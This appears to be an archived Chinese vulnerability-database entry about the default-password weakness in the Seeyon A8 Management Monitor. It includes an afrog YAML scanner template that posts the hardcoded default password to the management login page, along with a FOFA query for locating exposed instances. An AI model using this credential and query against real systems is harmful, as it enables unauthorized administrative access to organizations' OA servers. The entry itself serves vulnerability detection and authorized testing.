---
title: 'seeyon-a8-management-monitor-default-password: A8 Management Monitor Default Password'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: seeyon A8 Management Monitor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
biupoc_url: https://poc.biu.life/ti/UrwTqokpjQ7mYhO_QABvc_-eUYJuGzS3M31Gay6aG3focsyMgNFnvbSv96In67p3ndt3Rcf3YJHFBjV6z47vwKfNaUpyNZVGEKyxTcmsoZ1SHTZyU6cw4Lk
references:
- https://s4e.io/tools/seeyon-a8-management-monitor-default-login-scanner
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
---

# seeyon-a8-management-monitor-default-password: A8 Management Monitor Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UrwTqokpjQ7mYhO_QABvc_-eUYJuGzS3M31Gay6aG3focsyMgNFnvbSv96In67p3ndt3Rcf3YJHFBjV6z47vwKfNaUpyNZVGEKyxTcmsoZ1SHTZyU6cw4Lk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：seeyon A8 Management Monitor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A8 Management Monitor1.登录页面：/seeyon/management/index.jsp2.默认密码：WLCCYBD@SEEYONfofa：app="致远互联-OA"

## PoC

```yaml
id: seeyon-a8-management-monitor-default-password

info:
  name: A8 Management Monitor Default Password
  author: zan8in
  severity: medium
  verified: true
  description: |-
    A8 Management Monitor 
    1.登录页面：/seeyon/management/index.jsp
    2.默认密码：WLCCYBD@SEEYON
    fofa：app="致远互联-OA"
  tags: default-login,seeyon-a8-management-monitor
  created: 2023/10/30

rules:
  r0:
    request:
      method: GET
      path: /seeyon/management/index.jsp
    expression: response.status == 200 && response.body.ibcontains(b'<title>A8 Management Monitor</title>')
  r1:
    request:
      method: POST
      path: /seeyon/management/index.jsp
      body: password=WLCCYBD@SEEYON
    expression: response.status == 302 && response.raw_header.ibcontains(b'/seeyon/management/status.jsp')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_seeyon-a8-management-monitor-default-password-a8-management-monitor-default-password.yaml`](../../pocs/2025/2025_seeyon-a8-management-monitor-default-password-a8-management-monitor-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
- https://s4e.io/tools/seeyon-a8-management-monitor-default-login-scanner
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/default-pwd/seeyon-a8-management-monitor-default-password.yaml
